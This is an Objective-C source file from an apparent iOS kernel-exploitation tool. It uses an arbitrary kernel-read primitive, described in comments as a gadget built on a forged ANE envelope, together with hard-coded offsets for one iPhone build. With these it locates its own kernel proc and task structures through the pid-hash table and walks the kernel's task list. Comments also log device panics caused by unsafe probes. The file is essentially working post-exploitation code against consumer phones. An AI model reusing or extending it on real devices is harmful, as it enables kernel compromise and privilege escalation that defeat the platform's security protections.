#import "taskwalk.h"
#import <fcntl.h>
#import <unistd.h>
#import <time.h>
#import <stdlib.h>
#import <string.h>
#import <stdio.h>

// ---- 24B119 / T8110 (iPhone14,2) constants, mirrored from KProbe/main.m ----
#define TW_PID_HASH_DESC_BASE  0xfffffff00adf42d8ULL
#define TW_DATA_LANDMARK_BASE  0xfffffff00ad20000ULL
#define TW_DATA_LANDMARK_TEXT  "Reading startup extensions."
// Runtime hint supplied for the read-only desc window probe. A real descriptor
// carries a small shift (0x000c..0x0038) in bits[63:48]; a window hit tells us
// TW_PID_HASH_DESC_BASE is off by a constant rather than kread being broken.
#define TW_DESC_WINDOW_HINT    0xfffffff03fac42d8ULL
#define TW_DESC_HI16_LO        0x000cULL
#define TW_DESC_HI16_HI        0x0038ULL
#define TW_PROC_PROC_RO_OFF    0x18ULL
#define TW_PROC_RO_TASK_OFF    0x08ULL
#define TW_PROC_PID_OFF        0x60ULL
#define TW_TASK_PROC_RO_OFF    0x3c8ULL
#define TW_TASK_MAP_OFF_DRAFT  0x38ULL   // value quoted in the probe draft, to be checked against 0x28

typedef struct {
    int      batch_reads;
    int      sleep_ms;
    int      max_tasks;
    uint64_t scan_lo;
    uint64_t scan_hi;
    uint64_t map_off;
    int      do_walk;
} tw_cfg_t;

static tw_cfg_t          g_cfg;
static uint64_t          g_slide;
static krw_log_block_t   g_log;
static int               g_fd = -1;
static unsigned          g_window_reads;
static unsigned long     g_reads_ok;
static unsigned long     g_reads_fail;

static void tw_log(NSString *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    if (g_log) g_log(s);
}

// Durable checkpoint: one line, appended and fsync'd before the read is issued.
static void tw_ckpt(const char *fmt, ...) {
    if (g_fd < 0) return;
    char body[480];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(body, sizeof(body), fmt, ap);
    va_end(ap);
    char line[560];
    int n = snprintf(line, sizeof(line), "t=%ld %s\n", (long)time(NULL), body);
    if (n > 0) {
        ssize_t w = write(g_fd, line, (size_t)n);
        (void)w;
        fsync(g_fd);
    }
}

static BOOL tw_is_kptr(uint64_t v) { return v >= 0xfffffff000000000ULL; }

static void tw_throttle_tick(void) {
    g_window_reads++;
    if (g_cfg.batch_reads > 0 && g_window_reads >= (unsigned)g_cfg.batch_reads) {
        g_window_reads = 0;
        int ms = g_cfg.sleep_ms;
        if (ms < 0) ms = 0;
        if (ms > 10000) ms = 10000;
        usleep((useconds_t)ms * 1000u);
    }
}

static int tw_read(uint64_t addr, void *out, size_t size) {
    tw_throttle_tick();
    int st = krw_kreadbuf(addr, out, size);
    if (st == KRWStatusOK) g_reads_ok++; else g_reads_fail++;
    return st;
}

static BOOL tw_read64(uint64_t addr, uint64_t *out) {
    uint64_t v = 0;
    if (tw_read(addr, &v, sizeof(v)) != KRWStatusOK) return NO;
    *out = v;
    return YES;
}

static BOOL tw_read32(uint64_t addr, uint32_t *out) {
    uint32_t v = 0;
    if (tw_read(addr, &v, sizeof(v)) != KRWStatusOK) return NO;
    *out = v;
    return YES;
}

static void tw_load_cfg(void) {
    g_cfg.batch_reads = 8;
    g_cfg.sleep_ms    = 50;
    g_cfg.max_tasks   = 64;
    g_cfg.scan_lo     = 0x00;
    g_cfg.scan_hi     = 0x200;
    g_cfg.map_off     = 0x28;
    g_cfg.do_walk     = 1;

    NSString *path = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents/KProbe/taskwalk.cfg"];
    NSString *txt = [NSString stringWithContentsOfFile:path encoding:NSUTF8StringEncoding error:nil];
    if (!txt) return;
    NSCharacterSet *ws = [NSCharacterSet whitespaceCharacterSet];
    for (NSString *raw in [txt componentsSeparatedByCharactersInSet:[NSCharacterSet newlineCharacterSet]]) {
        NSString *line = [raw stringByTrimmingCharactersInSet:ws];
        if (line.length == 0 || [line hasPrefix:@"#"]) continue;
        NSArray<NSString *> *kv = [line componentsSeparatedByString:@"="];
        if (kv.count != 2) continue;
        NSString *k = [kv[0] stringByTrimmingCharactersInSet:ws];
        NSString *v = [kv[1] stringByTrimmingCharactersInSet:ws];
        unsigned long long n = strtoull(v.UTF8String, NULL, 0);
        if      ([k isEqualToString:@"batch_reads"]) g_cfg.batch_reads = (int)n;
        else if ([k isEqualToString:@"sleep_ms"])    g_cfg.sleep_ms    = (int)n;
        else if ([k isEqualToString:@"max_tasks"])   g_cfg.max_tasks   = (int)n;
        else if ([k isEqualToString:@"scan_lo"])     g_cfg.scan_lo     = (uint64_t)n;
        else if ([k isEqualToString:@"scan_hi"])     g_cfg.scan_hi     = (uint64_t)n;
        else if ([k isEqualToString:@"map_off"])     g_cfg.map_off     = (uint64_t)n;
        else if ([k isEqualToString:@"do_walk"])     g_cfg.do_walk     = (int)n;
    }
}

static uint32_t tw_pid_hash(uint32_t pid) {
    pid ^= pid >> 16;
    pid *= 0x7feb352dU;
    pid ^= pid >> 15;
    pid *= 0x846ca68bU;
    pid ^= pid >> 16;
    return pid;
}

// Descriptor candidates discovered by the read-only window probe, plus the
// static base and the caller-supplied runtime hint. phase1 consumes this list.
#define TW_DESC_CAND_CAP 16
static uint64_t g_descCand[TW_DESC_CAND_CAP];
static unsigned g_descCandCount;

static void tw_add_desc_cand(uint64_t addr) {
    for (unsigned i = 0; i < g_descCandCount; i++) {
        if (g_descCand[i] == addr) return;
    }
    if (g_descCandCount < TW_DESC_CAND_CAP) g_descCand[g_descCandCount++] = addr;
}

static BOOL tw_desc_hi16_small(uint64_t v) {
    uint64_t hi16 = (v >> 48) & 0xffffULL;
    return hi16 >= TW_DESC_HI16_LO && hi16 <= TW_DESC_HI16_HI;
}

// ---- read-only verification 1: __DATA landmark ----
// 0xfffffff00ad20000 holds "Reading startup extensions." in the static image
// (kernelcache __KLDDATA file offset 0x3d1c000). Runtime address is +slide.
// PASS   -> kread is trustworthy on __DATA, so phase1 failure is an offset problem.
// MISMATCH -> kread on __DATA is unreliable; repair the read channel first.
static BOOL tw_verify_data_landmark(void) {
    uint64_t addr = TW_DATA_LANDMARK_BASE + g_slide;
    char buf[32] = {0};
    size_t n = sizeof(TW_DATA_LANDMARK_TEXT) - 1;
    tw_ckpt("PENDING phase=0.5 field=data_landmark addr=0x%llx", addr);
    int st = tw_read(addr, buf, n);
    if (st != KRWStatusOK) {
        tw_log(@"[TWLANDMARK] addr=0x%llx READ FAILED st=%d err=%@ -> __DATA 不可靠，先修读通道",
               addr, st, krw_last_error());
        tw_ckpt("FAIL phase=0.5 landmark read st=%d", st);
        return NO;
    }
    uint64_t q = 0;
    memcpy(&q, buf, 8);
    BOOL ok = (memcmp(buf, TW_DATA_LANDMARK_TEXT, n) == 0);
    tw_log(@"[TWLANDMARK] addr=0x%llx qword=0x%016llx expect=0x20676e6964616552 text=\"%.27s\" -> %@",
           addr, (unsigned long long)q, buf,
           ok ? @"PASS (kread 对 __DATA 可信；phase1 属偏移问题)" :
                @"MISMATCH (kread 对 __DATA 不可靠，先修读通道)");
    tw_ckpt("%s phase=0.5 landmark qword=0x%016llx", ok ? "PASS" : "FAIL",
            (unsigned long long)q);
    return ok;
}

// ---- read-only verification 2: descriptor window probe ----
// Probe -0x8000/+0x4000/+0x8000 around the runtime hint 0xfffffff03fac42d8
// (and around TW_PID_HASH_DESC_BASE + slide when different). A real desc has a
// small shift in bits[63:48] (0x000c..0x0038). Hit -> desc base is off by a
// constant; all 0xff37... -> kread values are not trustworthy.
static void tw_verify_desc_window(void) {
    static const long long woffs[3] = { -0x8000LL, 0x4000LL, 0x8000LL };
    uint64_t bases[2] = { TW_DESC_WINDOW_HINT, TW_PID_HASH_DESC_BASE + g_slide };
    int smallHits = 0, ff37Hits = 0, reads = 0;

    for (int bi = 0; bi < 2; bi++) {
        if (bi == 1 && bases[1] == bases[0]) continue;
        for (int wi = 0; wi < 3; wi++) {
            uint64_t wa = (uint64_t)((long long)bases[bi] + woffs[wi]);
            uint64_t wv = 0;
            tw_ckpt("PENDING phase=0.5 field=desc_window bi=%d off=%+lld addr=0x%llx",
                    bi, woffs[wi], wa);
            if (!tw_read64(wa, &wv)) {
                tw_log(@"[TWWINDOW] base=0x%llx off=%+lld addr=0x%llx READ FAILED err=%@",
                       bases[bi], woffs[wi], wa, krw_last_error());
                continue;
            }
            uint64_t hi16 = (wv >> 48) & 0xffffULL;
            BOOL small = tw_desc_hi16_small(wv);
            reads++;
            if (small) { smallHits++; tw_add_desc_cand(wa); }
            if (hi16 == 0xff37ULL) ff37Hits++;
            tw_log(@"[TWWINDOW] base=0x%llx off=%+lld addr=0x%llx val=0x%016llx hi16=0x%04llx %@",
                   bases[bi], woffs[wi], wa, (unsigned long long)wv,
                   (unsigned long long)hi16, small ? @"SMALL(desc candidate)" : @"");
        }
    }
    if (smallHits > 0) {
        tw_log(@"[TWWINDOW] VERDICT: small hi16 in 0x%04llx..0x%04llx (%d hit) -> TW_PID_HASH_DESC_BASE 偏了；候选已加入 phase1",
               TW_DESC_HI16_LO, TW_DESC_HI16_HI, smallHits);
        tw_ckpt("PASS phase=0.5 window small_hits=%d", smallHits);
    } else if (reads > 0 && ff37Hits == reads) {
        tw_log(@"[TWWINDOW] VERDICT: all 0xff37... (%d/%d) -> 读数不可靠", ff37Hits, reads);
        tw_ckpt("FAIL phase=0.5 window all_ff37 reads=%d", reads);
    } else {
        tw_log(@"[TWWINDOW] VERDICT: no small hi16 (%d reads, %d ff37)", reads, ff37Hits);
        tw_ckpt("FAIL phase=0.5 window no_small hits=%d", smallHits);
    }
}

// Resolve the calling process' proc / proc_ro / task through the kernel's
// pid-hash bucket table. Same walk as ktask_from_pid() in main.m, but tries
// every read-only descriptor candidate collected in phase 0.5.
static BOOL tw_resolve_self(uint64_t *out_proc, uint64_t *out_proc_ro, uint64_t *out_task) {
    uint64_t kbase = 0xfffffff007004000ULL + g_slide;
    uint64_t descAddr = TW_PID_HASH_DESC_BASE + g_slide;
    uint64_t desc = 0;
    BOOL found = NO;

    tw_add_desc_cand(descAddr);
    tw_add_desc_cand(TW_DESC_WINDOW_HINT);

    for (unsigned ci = 0; ci < g_descCandCount; ci++) {
        uint64_t ca = g_descCand[ci];
        uint64_t d = 0;
        tw_ckpt("PENDING phase=1 field=pid_hash_desc cand=%u addr=0x%llx", ci, ca);
        if (!tw_read64(ca, &d) || !d) continue;
        if (!tw_desc_hi16_small(d)) {
            tw_log(@"[TWDESC] cand=%u addr=0x%llx desc=0x%016llx hi16=0x%04llx missing small shift",
                   ci, ca, (unsigned long long)d, (unsigned long long)((d >> 48) & 0xffffULL));
            continue;
        }
        unsigned shift = (unsigned)((d >> 48) & 0xff);
        uint64_t mask = UINT64_MAX >> shift;
        uint64_t table = d | 0x00ff000000000000ULL;
        // gate 1/2/3: shift, mask whitelist, table range+alignment.
        // Nothing reaches the transport unless all three pass, so an unparsable
        // desc can no longer turn into a kernel data abort in the aperture map.
        if (shift < 32 || shift > 55 ||
            (mask != 0xffULL && mask != 0x1ffULL && mask != 0x3ffULL &&
             mask != 0x7ffULL && mask != 0xfffULL) ||
            !tw_is_kptr(table) || table < kbase || table >= kbase + 0x40000000ULL ||
            (table & 7ULL) != 0) {
            tw_log(@"[TWGATE] cand=%u addr=0x%llx FAIL desc=0x%016llx shift=%u mask=0x%llx table=0x%llx kbase=0x%llx",
                   ci, ca, (unsigned long long)d, shift, (unsigned long long)mask,
                   (unsigned long long)table, (unsigned long long)kbase);
            continue;
        }
        tw_log(@"[TWDESC] cand=%u addr=0x%llx desc=0x%016llx shift=%u mask=0x%llx table=0x%llx SELECTED",
               ci, ca, (unsigned long long)d, shift, (unsigned long long)mask,
               (unsigned long long)table);
        descAddr = ca;
        desc = d;
        found = YES;
        break;
    }
    if (!found) {
        tw_log(@"[TWDESC] FAIL: no valid pid-hash descriptor in %u candidates", g_descCandCount);
        return NO;
    }

    unsigned shift = (unsigned)((desc >> 48) & 0xff);
    uint64_t mask = UINT64_MAX >> shift;
    uint64_t table = desc | 0x00ff000000000000ULL;
    uint64_t index = tw_pid_hash((uint32_t)getpid()) & mask;
    tw_log(@"[TWGATE] desc_addr=0x%llx desc=0x%llx shift=%u mask=0x%llx table=0x%llx index=0x%llx kbase=0x%llx",
           descAddr, (unsigned long long)desc, shift, (unsigned long long)mask,
           (unsigned long long)table, (unsigned long long)index, (unsigned long long)kbase);

    uint64_t link = 0;
    tw_ckpt("PENDING phase=1 field=bucket_head addr=0x%llx", table + index * 8);
    if (!tw_read64(table + index * 8, &link) || !link) return NO;
    uint64_t proc = 0;
    for (unsigned depth = 0; depth < 16 && link; depth++) {
        uint32_t pidWord = 0;
        tw_ckpt("PENDING phase=1 field=link_pid addr=0x%llx depth=%u", link - 0x40, depth);
        if (!tw_read32(link - 0x40, &pidWord)) break;
        if (pidWord == (uint32_t)getpid()) { proc = link - 0xa0; break; }
        uint64_t next = 0;
        tw_ckpt("PENDING phase=1 field=link_next addr=0x%llx depth=%u", link, depth);
        if (!tw_read64(link, &next)) break;
        link = next;
    }
    if (!proc) { tw_log(@"pid %d absent from its hash bucket", getpid()); return NO; }
    uint64_t proc_ro = 0, task = 0;
    tw_ckpt("PENDING phase=1 field=proc_ro addr=0x%llx", proc + TW_PROC_PROC_RO_OFF);
    if (!tw_read64(proc + TW_PROC_PROC_RO_OFF, &proc_ro) || !proc_ro) return NO;
    tw_ckpt("PENDING phase=1 field=proc_ro_task addr=0x%llx", proc_ro + TW_PROC_RO_TASK_OFF);
    if (!tw_read64(proc_ro + TW_PROC_RO_TASK_OFF, &task) || !task) return NO;
    *out_proc = proc; *out_proc_ro = proc_ro; *out_task = task;
    return YES;
}

int tw_run(uint64_t kernelSlide, krw_log_block_t log) {
    g_slide = kernelSlide;
    g_log = log;
    g_reads_ok = 0; g_reads_fail = 0; g_window_reads = 0;
    g_descCandCount = 0;

    tw_load_cfg();

    NSString *dir = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents/KProbe"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir withIntermediateDirectories:YES attributes:nil error:nil];
    NSString *ppath = [dir stringByAppendingPathComponent:@"taskwalk_progress.log"];
    g_fd = open(ppath.fileSystemRepresentation, O_WRONLY | O_CREAT | O_APPEND, 0644);

    tw_log(@"cfg batch_reads=%d sleep_ms=%d max_tasks=%d map_off=0x%llx scan=0x%llx..0x%llx walk=%d",
           g_cfg.batch_reads, g_cfg.sleep_ms, g_cfg.max_tasks,
           (unsigned long long)g_cfg.map_off, (unsigned long long)g_cfg.scan_lo,
           (unsigned long long)g_cfg.scan_hi, g_cfg.do_walk);
    tw_ckpt("BOOT slide=0x%llx batch_reads=%d sleep_ms=%d max_tasks=%d map_off=0x%llx scan_lo=0x%llx scan_hi=0x%llx walk=%d",
            (unsigned long long)g_slide, g_cfg.batch_reads, g_cfg.sleep_ms, g_cfg.max_tasks,
            (unsigned long long)g_cfg.map_off, (unsigned long long)g_cfg.scan_lo,
            (unsigned long long)g_cfg.scan_hi, g_cfg.do_walk);

    // ---- phase 0: KRW sanity ----
    KRWInfo info = krw_info();
    tw_ckpt("PENDING phase=0 field=kernel_magic addr=0x%llx", info.kernelBase);
    uint32_t magic = 0;
    BOOL ok = tw_read32(info.kernelBase, &magic);
    tw_log(@"phase0 kernelBase=0x%llx slide=0x%llx magic=0x%08x ok=%d",
           (unsigned long long)info.kernelBase, (unsigned long long)g_slide, magic, ok);
    if (!ok || magic != 0xfeedfacf) {
        tw_log(@"phase0 FAILED: cannot read the Mach-O header at kernelBase");
        tw_ckpt("ABORT phase=0 ok=%d magic=0x%08x", ok, magic);
        if (g_fd >= 0) { close(g_fd); g_fd = -1; }
        return 1;
    }

    // ---- phase 0.5: speculative read-only probes (OPT-IN) ----
    // The ANE read gadget performs a plain EL1 load on the forged envelope
    // (envelope + 0x40 = target).  An unmapped target therefore panics the
    // kernel in AppleH11ANEInterface instead of returning a kread error:
    //   24B119 far=0xfffffff039fb8000 = 0xfffffff00ad20000 + slide 0x2f298000
    //   is __KLDDATA, which is not mapped at runtime (ESR 0x96000007, L3
    //   translation fault).  Never issue speculative reads by default.
    // --tw-unsafe-probe is permanently disabled: its static __KLDDATA
    // landmark address (0xfffffff00ad20000 + slide) is unmapped at runtime,
    // so the ANE kernel-side ldr takes an L3 translation fault and panics
    // the whole device (observed twice: far=0xfffffff039fb8000 @ slide
    // 0x2f298000 and far=0xfffffff03b900000 @ slide 0x30be0000).  No
    // krw.args switch may re-enable this path.
    BOOL unsafeProbe = NO;
    (void)unsafeProbe;
    if (!unsafeProbe) {
        tw_log(@"phase0 OK: kread on kernelBase verified; speculative __DATA landmark/window/desc probes DISABLED (permanently disabled: static __KLDDATA is unmapped and panics ANE)");
        tw_ckpt("PASS phase=0 kernel_magic_only");
        if (g_fd >= 0) { close(g_fd); g_fd = -1; }
        return 0;
    }
    BOOL landmarkOK = tw_verify_data_landmark();
    tw_verify_desc_window();
    if (!landmarkOK) {
        tw_log(@"phase0.5 FAILED: __DATA landmark mismatch; kread unreliable, repair read channel before phase1");
        tw_ckpt("ABORT phase=0.5 landmark_unreliable");
        if (g_fd >= 0) { close(g_fd); g_fd = -1; }
        return 5;
    }

    // ---- phase 1: resolve self task, validate back-references ----
    uint64_t proc = 0, proc_ro = 0, task = 0;
    if (!tw_resolve_self(&proc, &proc_ro, &task)) {
        tw_log(@"phase1 FAILED: self task unresolved");
        tw_ckpt("ABORT phase=1 unresolved");
        if (g_fd >= 0) { close(g_fd); g_fd = -1; }
        return 2;
    }
    tw_log(@"phase1 proc=0x%llx proc_ro=0x%llx task=0x%llx",
           (unsigned long long)proc, (unsigned long long)proc_ro, (unsigned long long)task);

    uint32_t pid = 0;
    tw_ckpt("PENDING phase=1 field=p_pid addr=0x%llx", proc + TW_PROC_PID_OFF);
    tw_read32(proc + TW_PROC_PID_OFF, &pid);
    uint64_t backref = 0;
    tw_ckpt("PENDING phase=1 field=task_proc_ro addr=0x%llx", task + TW_TASK_PROC_RO_OFF);
    tw_read64(task + TW_TASK_PROC_RO_OFF, &backref);
    tw_log(@"phase1 p_pid=%u expect=%d -> %@ ; task+0x3c8=0x%llx expect=0x%llx -> %@",
           pid, getpid(), pid == (uint32_t)getpid() ? @"OK" : @"MISMATCH",
           (unsigned long long)backref, (unsigned long long)proc_ro,
           backref == proc_ro ? @"OK" : @"MISMATCH");

    if (pid != (uint32_t)getpid() || backref != proc_ro) {
        tw_log(@"phase1 FAILED: back-reference validation did not hold; not walking");
        tw_ckpt("ABORT phase=1 validation pid=%u backref=0x%llx", pid, (unsigned long long)backref);
        if (g_fd >= 0) { close(g_fd); g_fd = -1; }
        return 3;
    }

    // ---- phase 2: task->map candidate check (0x28 calibrated vs 0x38 draft) ----
    uint64_t offs[3] = { g_cfg.map_off, 0x28ULL, TW_TASK_MAP_OFF_DRAFT };
    uint64_t map_best = 0;
    for (int i = 0; i < 3; i++) {
        uint64_t off = offs[i];
        uint64_t v = 0;
        tw_ckpt("PENDING phase=2 field=map_candidate addr=0x%llx", task + off);
        if (tw_read64(task + off, &v) != YES) { tw_log(@"phase2 +0x%llx read failed", (unsigned long long)off); continue; }
        BOOL kptr = tw_is_kptr(v);
        uint64_t hdr0 = 0, hdr1 = 0;
        BOOL readable = NO;
        if (kptr) {
            tw_ckpt("PENDING phase=2 field=map_candidate_hdr addr=0x%llx", v);
            readable = (tw_read64(v, &hdr0) == YES);
            if (readable) readable = (tw_read64(v + 8, &hdr1) == YES);
        }
        tw_log(@"phase2 task+0x%llx = 0x%012llx kptr=%d readable=%d hdr=[0x%016llx,0x%016llx]",
               (unsigned long long)off, (unsigned long long)v, kptr, readable,
               (unsigned long long)hdr0, (unsigned long long)hdr1);
        if (off == g_cfg.map_off && kptr && readable) map_best = v;
    }
    tw_log(@"phase2 map_off=0x%llx map=0x%llx", (unsigned long long)g_cfg.map_off,
           (unsigned long long)map_best);

    if (!g_cfg.do_walk) {
        tw_log(@"done: walk disabled by cfg");
        if (g_fd >= 0) { close(g_fd); g_fd = -1; }
        return 0;
    }

    // ---- phase 3: discover the struct task list linkage at runtime ----
    // A queue node at `task+off` must satisfy: next->prev == &node and
    // prev->next == &node. Reciprocal pointers cannot be faked by stale data.
    uint64_t link_off = 0;
    if (g_cfg.scan_hi > g_cfg.scan_lo) {
        for (uint64_t off = g_cfg.scan_lo; off + 0x10 <= g_cfg.scan_hi; off += 8) {
            uint64_t n = 0, p = 0;
            tw_ckpt("PENDING phase=3 field=scan_next task=0x%llx off=0x%llx",
                    (unsigned long long)task, (unsigned long long)off);
            if (tw_read64(task + off, &n) != YES) continue;
            if (!tw_is_kptr(n) || n == task + off) continue;
            if (tw_read64(task + off + 8, &p) != YES) continue;
            if (!tw_is_kptr(p) || p == task + off) continue;
            uint64_t nn = 0, pp = 0;
            tw_ckpt("PENDING phase=3 field=reciprocal next=0x%llx prev=0x%llx",
                    (unsigned long long)n, (unsigned long long)p);
            if (tw_read64(n + 8, &nn) != YES) continue;
            if (nn != task + off) continue;
            if (tw_read64(p, &pp) != YES) continue;
            if (pp != task + off) continue;
            link_off = off;
            break;
        }
    }
    if (!link_off) {
        tw_log(@"phase3: no reciprocal list node found in task+[0x%llx,0x%llx); walk skipped",
               (unsigned long long)g_cfg.scan_lo, (unsigned long long)g_cfg.scan_hi);
        tw_ckpt("STOP phase=3 link_off=0");
        if (g_fd >= 0) { close(g_fd); g_fd = -1; }
        return 4;
    }
    tw_log(@"phase3 link_off=0x%llx (next at task+link_off, prev at task+link_off+8)",
           (unsigned long long)link_off);
    tw_ckpt("FOUND link_off=0x%llx", (unsigned long long)link_off);

    // ---- phase 4: circular walk, started from self (no head symbol needed) ----
    uint64_t start = task + link_off;
    uint64_t node = start;
    uint64_t cur_task = task;
    int walked = 0;
    for (int i = 0; i < g_cfg.max_tasks; i++) {
        uint64_t nxt = 0;
        tw_ckpt("PENDING phase=4 field=next idx=%d cur_task=0x%llx node=0x%llx",
                i, (unsigned long long)cur_task, (unsigned long long)node);
        if (tw_read64(node, &nxt) != YES) { tw_log(@"phase4 idx=%d read next failed", i); break; }
        if (nxt == start) {
            tw_log(@"phase4 list closed after %d tasks", walked);
            tw_ckpt("DONE phase=4 walked=%d list_closed=1", walked);
            break;
        }
        if (!tw_is_kptr(nxt) || nxt < link_off) {
            tw_log(@"phase4 idx=%d bad next=0x%llx", i, (unsigned long long)nxt);
            tw_ckpt("ABORT phase=4 idx=%d bad_next=0x%llx", i, (unsigned long long)nxt);
            break;
        }
        uint64_t next_task = nxt - link_off;
        uint64_t tmap = 0, tproc_ro = 0;
        tw_ckpt("PENDING phase=4 field=task_map idx=%d task=0x%llx",
                i, (unsigned long long)next_task);
        tw_read64(next_task + g_cfg.map_off, &tmap);
        tw_read64(next_task + TW_TASK_PROC_RO_OFF, &tproc_ro);
        tw_log(@"phase4 idx=%d task=0x%llx map=0x%llx proc_ro=0x%llx",
               i, (unsigned long long)next_task, (unsigned long long)tmap,
               (unsigned long long)tproc_ro);
        walked++;
        cur_task = next_task;
        node = nxt;
    }

    tw_log(@"summary walked=%d reads_ok=%lu reads_fail=%lu", walked, g_reads_ok, g_reads_fail);
    tw_ckpt("END walked=%d reads_ok=%lu reads_fail=%lu", walked, g_reads_ok, g_reads_fail);
    if (g_fd >= 0) { close(g_fd); g_fd = -1; }
    return 0;
}
